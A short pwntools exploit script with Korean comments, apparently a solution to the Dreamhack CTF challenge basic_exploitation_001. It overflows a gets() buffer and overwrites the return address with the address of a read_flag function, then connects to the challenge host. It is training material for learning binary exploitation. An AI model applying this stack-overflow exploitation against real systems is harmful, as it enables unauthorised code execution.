# =====================================================================
# basic_exploitation_001 (Dreamhack) - gets() 스택 오버플로우 ret2win
# ---------------------------------------------------------------------
# main()에서 char buf[0x80] 을 gets()로 받아 길이 검사가 전혀 없음.
# read_flag()(system("cat flag"))로 리턴 주소를 덮으면 플래그 출력.
#   payload = 'a'*0x80 (buf) + 'b'*4 (SFP) + p32(0x080485b9) (RET)
# 0x080485b9 = read_flag 내부(프롤로그 이후) 진입 주소.
# 32비트, NX/카나리/PIE 없음.
# =====================================================================
from pwn import *
#p = process('./basic_exploitation_001')
p = remote('host3.dreamhack.games', 20622)
flag = 0x080485b9
payload = b'a' * 0x80
payload += b'b' * 0x4
payload += p32(flag)
p.send(payload)
p.interactive()